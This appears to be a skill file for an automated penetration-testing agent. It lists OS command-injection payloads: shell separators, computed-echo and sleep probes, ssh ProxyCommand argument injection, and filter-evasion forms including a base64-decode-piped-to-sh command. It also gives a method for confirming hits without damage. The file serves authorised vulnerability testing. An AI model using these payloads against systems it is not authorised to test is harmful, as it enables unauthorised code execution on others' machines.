---
name: command-injection-payloads
description: Concrete OS command-injection payloads - separators, blind/time-based, argument injection, encodings - anchored to the command_injection oracle
---

# OS Command Injection — Payload Arsenal

Confirm with the `command_injection` oracle: it proves the input reached a shell by making the command do
something only a real execution would (a deterministic computed value echoed back, or a measured delay),
and checks a harmless control does NOT. Keep every payload non-destructive — a computed echo or a sleep,
never a write or delete.

## Key Vulnerabilities

### Command separators (the value is concatenated into a shell line)
- `; id` , `| id` , `|| id` , `& id` , `&& id`
- Newline-separated: `%0aid` ; backtick/substitution: `` `id` `` , `$(id)`
- Inside quotes already: `"; id; "` , `'; id; '` to close the surrounding quote first

### Deterministic echo (the oracle's preferred proof — no delay needed)
- `$(expr 613 \* 791)` or `` `expr 613 \* 791` `` → expect `484883` in the response
- `$(printf secai%s%s uniq marker)` → a unique token only command execution would produce
- Windows: `& set /a 613*791` ; `& echo secai-%random%`

### Blind / time-based (when no output returns)
- `; sleep 5` , `| sleep 5` , `$(sleep 5)` ; Windows `& ping -n 6 127.0.0.1`
- Pair a true delay against a `sleep 0` control so the oracle's timing gadget can separate signal from jitter

### Argument injection (input becomes an ARGV flag, not a shell string)
- A leading `-` turns input into an option: `-oProxyCommand=...` (ssh), `--use-askpass`, `-d` flags
- See the argument-injection skill: the fix is often a `--` terminator the app forgot, not shell escaping

## Testing Methodology

1. Decide whether the sink is a SHELL (`system`, `exec` with a string, backticks) or an ARGV call. Separators
   only work for a shell; an ARGV sink needs argument injection instead.
2. Prefer the deterministic-echo payload (`expr 613*791` → `484883`): send it through `run_oracle` →
   `command_injection`. Confirmation = the computed value appears and the harmless control's does not.
3. No output channel? Use the paired sleep/no-sleep timing payloads so the oracle confirms by a repeatable
   delay difference, not a single slow response (which could be load).
4. Filtered? Re-phrase with waf-bypass: `${IFS}` or `<` for blocked spaces, `i\d`/`i""d` to split the binary
   name, base64-pipe `echo <b64>|base64 -d|sh` — same execution, different surface form.

## Validation

The `command_injection` oracle confirms on a deterministic computed value (e.g. `484883` from `expr 613*791`) or a repeatable measured delay, with a harmless control showing neither. A guess that the sink 'looks like' a shell is never the proof.

## False Positives

- A reflected payload that is never executed (echoed back literally, including the `;id`) is not injection.
- A single slow response is not time-based injection — load causes that too; the oracle needs the paired sleep/no-sleep difference.
- An ARGV sink (no shell) will ignore `; id`; that is argument injection, judged differently, not a miss.
